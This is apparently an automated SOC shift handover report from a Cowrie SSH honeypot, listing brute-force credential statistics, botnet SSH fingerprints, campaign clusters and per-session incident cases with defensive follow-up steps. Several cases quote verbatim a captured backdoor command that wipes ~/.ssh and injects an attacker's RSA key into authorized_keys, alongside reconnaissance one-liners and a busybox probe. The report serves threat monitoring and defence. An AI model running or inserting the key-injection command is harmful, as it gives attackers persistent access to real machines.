# 🛡 THIR · SOC Shift Handover Report

| Field | Value |
|---|---|
| **Report Date** | 2026-12-17 |
| **Generated At** | 2026-12-17T17:29:34Z |
| **Shift Time** | 17:29 UTC |
| **Honeypot Status** | ✅ HEALTHY |
| **Source** | Cowrie SSH Honeypot · Oracle Cloud HA · Port 2222 |

---

## 📊 Executive Summary

| Metric | Value |
|---|---|
| Total Sessions Captured | **408** |
| Confirmed Threats | **361** |
| False Positives Filtered | **47** (11.5%) |
| Unique Attacker IPs | **165** |
| Countries of Origin | **40** |
| High Severity Cases | **271** |
| Medium Severity Cases | **0** |
| Low Severity Cases | **137** |
| Malware Samples Analyzed | **9** HIGH · **26** MED · 0 empty upload attempt(s) |

---

## 🔑 Credential Intelligence

| Metric | Value |
|---|---|
| Total Auth Attempts | **2979** |
| Unique Credential Pairs | **1781** |
| Unique Usernames | **511** |
| Unique Passwords | **996** |
| Successful Auth Pairs | **2947** |

**Top Usernames:**

| Username | Attempts |
|---|---|
| `root` | 987 |
| `admin` | 102 |
| `ubuntu` | 95 |
| `user` | 75 |
| `test` | 64 |

**Top Passwords:**

| Password | Attempts |
|---|---|
| `123456` | 171 |
| `123` | 81 |
| `1234` | 74 |
| `12345678` | 64 |
| `root` | 57 |

**Top Credential Pairs:**

| Username | Password | Attempts |
|---|---|---|
| `test` | `test` | 11 |
| `root` | `admin` | 10 |
| `root` | `123456` | 10 |
| `admin` | `admin` | 9 |
| `root` | `root` | 8 |

**⚠️ Successful Auth Pairs (Priority — cross-reference with IR cases):**

| Username | Password | Source IP | Timestamp |
|---|---|---|---|
| `root` | `admin` | `77.239.124.146` | 2026-12-17T02:55:03 |
| `ubuntu` | `123` | `77.239.124.146` | 2026-12-17T02:55:10 |
| `perforce` | `admin123` | `77.239.124.146` | 2026-12-17T02:55:16 |
| `root` | `qwertyuiopas` | `77.239.124.146` | 2026-12-17T02:55:22 |
| `node` | `1qaz2wsx` | `77.239.124.146` | 2026-12-17T02:55:29 |
| `root` | `mark` | `77.239.124.146` | 2026-12-17T02:55:35 |
| `ubuntu` | `www.163.com` | `77.239.124.146` | 2026-12-17T02:55:41 |
| `akash` | `Welcome@123` | `77.239.124.146` | 2026-12-17T02:55:48 |
| `ec2-user` | `123456` | `77.239.124.146` | 2026-12-17T02:55:54 |
| `huthabuk` | `huthabuk` | `77.239.124.146` | 2026-12-17T02:56:01 |
| `root` | `ZYO1234VPS` | `77.239.124.146` | 2026-12-17T02:56:07 |
| `postgres` | `123` | `77.239.124.146` | 2026-12-17T02:56:13 |
| `rdpuser` | `rdpuser` | `77.239.124.146` | 2026-12-17T02:56:20 |
| `appuser` | `appuser` | `77.239.124.146` | 2026-12-17T02:56:26 |
| `sysupdate` | `123456` | `77.239.124.146` | 2026-12-17T02:56:32 |
| `root` | `a123456` | `77.239.124.146` | 2026-12-17T02:56:38 |
| `amir` | `123456` | `77.239.124.146` | 2026-12-17T02:56:44 |
| `root` | `carnaval` | `77.239.124.146` | 2026-12-17T02:56:51 |
| `root` | `09N1RCa1Hs98` | `77.239.124.146` | 2026-12-17T02:56:58 |
| `minecraft` | `123` | `77.239.124.146` | 2026-12-17T02:57:04 |
_… 2927 more successful pair(s) in credentials.json_

---

## 🖥 SSH Fingerprint Intelligence

| Metric | Value |
|---|---|
| Total Sessions Parsed | **408** |
| Sessions with Fingerprint | **26** |
| Unique HASSH Fingerprints | **26** |

**Client Family Distribution:**

| Client Family | Sessions |
|---|---|
| Go SSH scanner | 238 |
| OpenSSH | 24 |
| Unknown | 10 |
| libssh | 9 |
| AsyncSSH (Python) | 2 |

**⚠️ Botnet/Scanner KEX Signatures Detected:**

| HASSH | Signature | Sessions | IPs |
|---|---|---|---|
| `2ec37a7cc8da...` | Mirai/variant | 200 | 6 |
| `f02b0c462905...` | libssh-based | 21 | 21 |
| `16443846184e...` | Generic scanner | 16 | 11 |
| `0a07365cc01f...` | Generic scanner | 7 | 3 |
| `7d01d047ace6...` | Mirai/variant | 5 | 3 |

**Top Fingerprints:**

| HASSH | Client | Sessions | IPs | Botnet Sig |
|---|---|---|---|---|
| `2ec37a7cc8da...` | Go SSH scanner | 200 | 6 | Mirai/variant |
| `f02b0c462905...` | OpenSSH | 21 | 21 | libssh-based |
| `16443846184e...` | Go SSH scanner | 16 | 11 | Generic scanner |
| `0a07365cc01f...` | Go SSH scanner | 7 | 3 | Generic scanner |
| `95420f9d932d...` | Unknown | 5 | 5 | — |
| `7d01d047ace6...` | Go SSH scanner | 5 | 3 | Mirai/variant |
| `dd9bcf093c35...` | Unknown | 3 | 3 | Mirai/variant |
| `084386fa7ae5...` | Go SSH scanner | 3 | 3 | Mirai/variant |

---

## ⚔️ Attack Campaign Intelligence

| Metric | Value |
|---|---|
| Total Command Clusters | **213** |
| Campaign Clusters | **6** |
| Highest Severity | **HIGH** |

**Active Campaigns:**

| Campaign | Severity | Sessions | IPs | TTPs |
|---|---|---|---|---|
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1070, T1140, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 20 | 20 | `T1021.004, T1078, T1082, T1592` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1105, T1059.004` |
| **Mirai/IoT Botnet** | 🔴 HIGH | 1 | 1 | `T1082, T1592, T1105, T1059.004` |
| **mdrfckr SSH Key Injection** | 🔴 HIGH | 2 | 2 | `T1021.004, T1078, T1070, T1140` |

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
linuxshell
```
```
shell
```
```
sh
```
Source IPs: `143.20.99.64`

**🔴 HIGH · mdrfckr SSH Key Injection**

> Backdoor SSH key injection campaign. Wipes existing authorized_keys and injects attacker public key.

Representative commands:
```
cd ~; chattr -ia .ssh; lockr -ia .ssh
```
```
cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~
```
```
echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname
```
```
cat /proc/loadavg
```
```
uptime
```
Source IPs: `152.32.163.183`, `98.70.48.241`, `78.135.111.47`, `42.96.20.16`, `51.91.96.79`, `103.63.101.24`

**🔴 HIGH · Mirai/IoT Botnet**

> Mirai-family IoT botnet. Executes busybox payloads for DDoS bot recruitment.

Representative commands:
```
enable
```
```
system
```
```
shell
```
```
sh
```
```
cat /proc/mounts; /bin/busybox HVMJG
```
Source IPs: `94.183.6.186`

---

## 🌐 ASN Cluster Intelligence

| Metric | Value |
|---|---|
| Total IPs Analysed | **165** |
| Unique ASNs | **87** |
| High-Risk ASNs | **65** |
| Anon Infrastructure ASNs | **0** |

**Top Attack ASNs:**

| ASN | Provider | IPs | Risk |
|---|---|---|---|
| `AS0` |  | 22 | HIGH |
| `AS396982` | Google LLC | 10 | LOW |
| `AS25369` | Hydra Communications Ltd | 9 | HIGH |
| `AS8075` | Microsoft Corporation | 7 | HIGH |
| `AS15169` | Google LLC | 5 | HIGH |
| `AS398324` | Censys, Inc. | 4 | HIGH |
| `AS201814` | MEVSPACE sp. z o.o. | 4 | HIGH |
| `AS45102` | Alibaba (US) Technology Co., Ltd. | 4 | HIGH |

---

---

## 🚨 Priority Cases — Immediate Attention (267)

> Cases with auth success, command execution, or file downloads.
> Each requires individual review. Never grouped.

### 🔴 HIGH · IR-1f7d02cda081

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]146` |
| **First Seen** | 2026-12-17 02:55 |
| **Last Seen** | 2026-12-17 02:55 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 02:55:03` | `cowrie.session.connect` |
| `2026-12-17 02:55:03` | `cowrie.client.version` |
| `2026-12-17 02:55:03` | `cowrie.client.kex` |
| `2026-12-17 02:55:03` | `cowrie.login.success` |
| `2026-12-17 02:55:05` | `cowrie.session.params` |
| `2026-12-17 02:55:05` | `cowrie.command.input` |
| `2026-12-17 02:55:05` | `cowrie.log.closed` |
| `2026-12-17 02:55:05` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]146` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]146` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d6248b6fd8a6

| Field | Detail |
|---|---|
| **Source IP** | `20.229.185[.]186` |
| **First Seen** | 2026-12-17 03:06 |
| **Last Seen** | 2026-12-17 03:06 |
| **Session Duration** | 16s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname, cat /proc/loadavg, uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:06:31` | `cowrie.session.connect` |
| `2026-12-17 03:06:31` | `cowrie.client.version` |
| `2026-12-17 03:06:31` | `cowrie.client.kex` |
| `2026-12-17 03:06:32` | `cowrie.login.success` |
| `2026-12-17 03:06:33` | `cowrie.session.params` |
| `2026-12-17 03:06:33` | `cowrie.command.input` |
| `2026-12-17 03:06:33` | `cowrie.command.failed` |
| `2026-12-17 03:06:33` | `cowrie.log.closed` |
| `2026-12-17 03:06:34` | `cowrie.session.params` |
| `2026-12-17 03:06:34` | `cowrie.command.input` |
| `2026-12-17 03:06:34` | `cowrie.session.file_download` |
| `2026-12-17 03:06:34` | `cowrie.log.closed` |
| `2026-12-17 03:06:34` | `cowrie.session.params` |
| `2026-12-17 03:06:34` | `cowrie.command.input` |
| `2026-12-17 03:06:35` | `cowrie.log.closed` |
| … | _43 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `20.229.185[.]186` to AbuseIPDB if not already reported
- [ ] Block `20.229.185[.]186` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2d8a6ff50504

| Field | Detail |
|---|---|
| **Source IP** | `202.165.22[.]173` |
| **First Seen** | 2026-12-17 03:15 |
| **Last Seen** | 2026-12-17 03:15 |
| **Session Duration** | 26s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `cd ~; chattr -ia .ssh; lockr -ia .ssh, cd ~ && rm -rf .ssh && mkdir .ssh && echo "ssh-rsa AAAAB3NzaC1yc2EAAAABJQAAAQEArDp4cun2lhr4KUhBGE7VvAcwdli2a8dbnrTOrbMz1+5O73fcBOx8NVbUT0bUanUV9tJ2/9p7+vD0EpZ3Tz/+0kX34uAx1RV/75GVOmNx+9EuWOnvNoaJe0QXxziIg9eLBHpgLMuakb5+BgTFB+rKJAw9u9FSTDengvS8hX1kNFS4Mjux0hJOK8rvcEmPecjdySYMb66nylAKGwCEE6WEQHmd1mUPgHwGQ0hWCwsQk13yCGPK5w6hYp5zYkFnvlC8hGmd4Ww+u97k6pfTGTUbJk14ujvcD9iUKQTTWYYjIIu5PmUux5bsZ0R4WFwdIe6+i6rBLAsPKgAySVKPRK+oRw== mdrfckr">>.ssh/authorized_keys && chmod -R go= ~/.ssh && cd ~, echo __SSHB_0__; cat /proc/loadavg; ec=$?; echo; echo __SSHE_0_${ec}__; echo __SSHB_1__; uptime; ec=$?; echo; echo __SSHE_1_${ec}__; echo __SSHB_2__; cat /proc/uptime; ec=$?; echo; echo __SSHE_2_${ec}__; echo __SSHB_3__; uname -a; ec=$?; echo; echo __SSHE_3_${ec}__; echo __SSHB_4__; uname -r; ec=$?; echo; echo __SSHE_4_${ec}__; echo __SSHB_5__; cat /proc/version; ec=$?; echo; echo __SSHE_5_${ec}__; echo __SSHB_6__; cat /proc/sys/kernel/osrelease; ec=$?; echo; echo __SSHE_6_${ec}__; echo __SSHB_7__; hostname, cat /proc/loadavg, uptime` |
| **Download Attempts** | a8460f446be540410004b1a8db4083773fa46f7fe76fa84219c93daa1669f8f2 |
| **TTPs (MITRE)** | T1021.004 · T1078 · T1083 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:15:21` | `cowrie.session.connect` |
| `2026-12-17 03:15:21` | `cowrie.client.version` |
| `2026-12-17 03:15:21` | `cowrie.client.kex` |
| `2026-12-17 03:15:22` | `cowrie.login.success` |
| `2026-12-17 03:15:24` | `cowrie.session.params` |
| `2026-12-17 03:15:24` | `cowrie.command.input` |
| `2026-12-17 03:15:24` | `cowrie.command.failed` |
| `2026-12-17 03:15:24` | `cowrie.log.closed` |
| `2026-12-17 03:15:25` | `cowrie.session.params` |
| `2026-12-17 03:15:25` | `cowrie.command.input` |
| `2026-12-17 03:15:25` | `cowrie.session.file_download` |
| `2026-12-17 03:15:25` | `cowrie.log.closed` |
| `2026-12-17 03:15:26` | `cowrie.session.params` |
| `2026-12-17 03:15:26` | `cowrie.command.input` |
| `2026-12-17 03:15:26` | `cowrie.log.closed` |
| … | _43 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `202.165.22[.]173` to AbuseIPDB if not already reported
- [ ] Block `202.165.22[.]173` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Submit download hash(es) to VirusTotal
- [ ] Run Tool 31 malware analyzer on captured payload(s)
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-754b64cb8ccc

| Field | Detail |
|---|---|
| **Source IP** | `35.206.151[.]215` |
| **First Seen** | 2026-12-17 03:24 |
| **Last Seen** | 2026-12-17 03:24 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:24:23` | `cowrie.session.connect` |
| `2026-12-17 03:24:23` | `cowrie.login.success` |
| `2026-12-17 03:24:24` | `cowrie.session.params` |
| `2026-12-17 03:24:24` | `cowrie.command.input` |
| `2026-12-17 03:24:24` | `cowrie.command.failed` |
| `2026-12-17 03:24:24` | `cowrie.command.input` |
| `2026-12-17 03:24:24` | `cowrie.command.failed` |
| `2026-12-17 03:24:24` | `cowrie.command.input` |
| `2026-12-17 03:24:24` | `cowrie.log.closed` |
| `2026-12-17 03:24:24` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.151[.]215` to AbuseIPDB if not already reported
- [ ] Block `35.206.151[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-be5642a4abb3

| Field | Detail |
|---|---|
| **Source IP** | `35.206.151[.]215` |
| **First Seen** | 2026-12-17 03:24 |
| **Last Seen** | 2026-12-17 03:24 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `HL:19` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:24:24` | `cowrie.session.connect` |
| `2026-12-17 03:24:24` | `cowrie.login.success` |
| `2026-12-17 03:24:25` | `cowrie.session.params` |
| `2026-12-17 03:24:25` | `cowrie.command.input` |
| `2026-12-17 03:24:25` | `cowrie.command.failed` |
| `2026-12-17 03:24:25` | `cowrie.command.input` |
| `2026-12-17 03:24:26` | `cowrie.log.closed` |
| `2026-12-17 03:24:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.151[.]215` to AbuseIPDB if not already reported
- [ ] Block `35.206.151[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-93aa4b9f791e

| Field | Detail |
|---|---|
| **Source IP** | `35.206.151[.]215` |
| **First Seen** | 2026-12-17 03:24 |
| **Last Seen** | 2026-12-17 03:24 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:24:25` | `cowrie.session.connect` |
| `2026-12-17 03:24:25` | `cowrie.login.success` |
| `2026-12-17 03:24:25` | `cowrie.session.params` |
| `2026-12-17 03:24:25` | `cowrie.command.input` |
| `2026-12-17 03:24:25` | `cowrie.command.failed` |
| `2026-12-17 03:24:25` | `cowrie.command.input` |
| `2026-12-17 03:24:25` | `cowrie.command.failed` |
| `2026-12-17 03:24:25` | `cowrie.command.input` |
| `2026-12-17 03:24:26` | `cowrie.log.closed` |
| `2026-12-17 03:24:26` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.151[.]215` to AbuseIPDB if not already reported
- [ ] Block `35.206.151[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-d316cb143091

| Field | Detail |
|---|---|
| **Source IP** | `35.206.151[.]215` |
| **First Seen** | 2026-12-17 03:24 |
| **Last Seen** | 2026-12-17 03:24 |
| **Session Duration** | 5s |
| **Login Attempts** | 2 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:24:26` | `cowrie.session.connect` |
| `2026-12-17 03:24:26` | `cowrie.login.success` |
| `2026-12-17 03:24:26` | `cowrie.login.success` |
| `2026-12-17 03:24:26` | `cowrie.session.params` |
| `2026-12-17 03:24:31` | `cowrie.log.closed` |
| `2026-12-17 03:24:31` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.206.151[.]215` to AbuseIPDB if not already reported
- [ ] Block `35.206.151[.]215` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9b2f183e200f

| Field | Detail |
|---|---|
| **Source IP** | `35.206.151[.]215` |
| **First Seen** | 2026-12-17 03:24 |
| **Last Seen** | 2026-12-17 03:24 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: nerva/1.0, Content-Length: 399, Content-Type: text/xml; charset=utf-8, Soapaction: , Accept-Encoding: gzip` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:24:31` | `cowrie.session.connect` |
| `2026-12-17 03:24:31` | `cowrie.login.success` |
| `2026-12-17 03:24:32` | `cowrie.session.params` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.failed` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.failed` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.failed` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.failed` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.failed` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| `2026-12-17 03:24:32` | `cowrie.command.input` |
| … | _12 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `35.206.151[.]215` to AbuseIPDB if not already reported
- [ ] Block `35.206.151[.]215` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-bfced61da148

| Field | Detail |
|---|---|
| **Source IP** | `115.79.192[.]73` |
| **First Seen** | 2026-12-17 03:31 |
| **Last Seen** | 2026-12-17 03:31 |
| **Session Duration** | 7s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:31:11` | `cowrie.session.connect` |
| `2026-12-17 03:31:12` | `cowrie.client.version` |
| `2026-12-17 03:31:12` | `cowrie.client.kex` |
| `2026-12-17 03:31:17` | `cowrie.login.success` |
| `2026-12-17 03:31:19` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `115.79.192[.]73` to AbuseIPDB if not already reported
- [ ] Block `115.79.192[.]73` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-e22dd22ca7c1

| Field | Detail |
|---|---|
| **Source IP** | `14.161.40[.]22` |
| **First Seen** | 2026-12-17 03:31 |
| **Last Seen** | 2026-12-17 03:31 |
| **Session Duration** | 4s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:31:33` | `cowrie.session.connect` |
| `2026-12-17 03:31:33` | `cowrie.client.version` |
| `2026-12-17 03:31:33` | `cowrie.client.kex` |
| `2026-12-17 03:31:35` | `cowrie.login.success` |
| `2026-12-17 03:31:37` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `14.161.40[.]22` to AbuseIPDB if not already reported
- [ ] Block `14.161.40[.]22` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-9b5100d7887a

| Field | Detail |
|---|---|
| **Source IP** | `35.210.203[.]172` |
| **First Seen** | 2026-12-17 03:38 |
| **Last Seen** | 2026-12-17 03:38 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:38:16` | `cowrie.session.connect` |
| `2026-12-17 03:38:16` | `cowrie.login.success` |
| `2026-12-17 03:38:16` | `cowrie.session.params` |
| `2026-12-17 03:38:16` | `cowrie.command.input` |
| `2026-12-17 03:38:16` | `cowrie.command.failed` |
| `2026-12-17 03:38:16` | `cowrie.command.input` |
| `2026-12-17 03:38:16` | `cowrie.command.failed` |
| `2026-12-17 03:38:16` | `cowrie.command.input` |
| `2026-12-17 03:38:16` | `cowrie.log.closed` |
| `2026-12-17 03:38:16` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.203[.]172` to AbuseIPDB if not already reported
- [ ] Block `35.210.203[.]172` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-8dc3f8ac742e

| Field | Detail |
|---|---|
| **Source IP** | `35.210.18[.]235` |
| **First Seen** | 2026-12-17 03:49 |
| **Last Seen** | 2026-12-17 03:49 |
| **Session Duration** | 2s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 03:49:31` | `cowrie.session.connect` |
| `2026-12-17 03:49:31` | `cowrie.client.version` |
| `2026-12-17 03:49:31` | `cowrie.client.kex` |
| `2026-12-17 03:49:33` | `cowrie.login.success` |
| `2026-12-17 03:49:33` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `35.210.18[.]235` to AbuseIPDB if not already reported
- [ ] Block `35.210.18[.]235` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-2d4ea8709d09

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]146` |
| **First Seen** | 2026-12-17 04:00 |
| **Last Seen** | 2026-12-17 04:00 |
| **Session Duration** | 1s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:00:03` | `cowrie.session.connect` |
| `2026-12-17 04:00:03` | `cowrie.client.version` |
| `2026-12-17 04:00:03` | `cowrie.client.kex` |
| `2026-12-17 04:00:03` | `cowrie.login.success` |
| `2026-12-17 04:00:04` | `cowrie.session.params` |
| `2026-12-17 04:00:04` | `cowrie.command.input` |
| `2026-12-17 04:00:04` | `cowrie.log.closed` |
| `2026-12-17 04:00:04` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]146` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]146` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-a644cb33b720

| Field | Detail |
|---|---|
| **Source IP** | `117.72.158[.]83` |
| **First Seen** | 2026-12-17 04:01 |
| **Last Seen** | 2026-12-17 04:06 |
| **Session Duration** | 301s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **TTPs (MITRE)** | T1078 · T1105 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:01:34` | `cowrie.session.connect` |
| `2026-12-17 04:01:34` | `cowrie.client.version` |
| `2026-12-17 04:01:34` | `cowrie.client.kex` |
| `2026-12-17 04:01:35` | `cowrie.login.success` |
| `2026-12-17 04:06:35` | `cowrie.session.file_upload` |
| `2026-12-17 04:06:35` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `117.72.158[.]83` to AbuseIPDB if not already reported
- [ ] Block `117.72.158[.]83` at perimeter firewall / security group
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-f54e2d2df682

| Field | Detail |
|---|---|
| **Source IP** | `35.210.204[.]95` |
| **First Seen** | 2026-12-17 04:02 |
| **Last Seen** | 2026-12-17 04:02 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `Accept: application/json, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-17 04:02:01` | `cowrie.session.connect` |
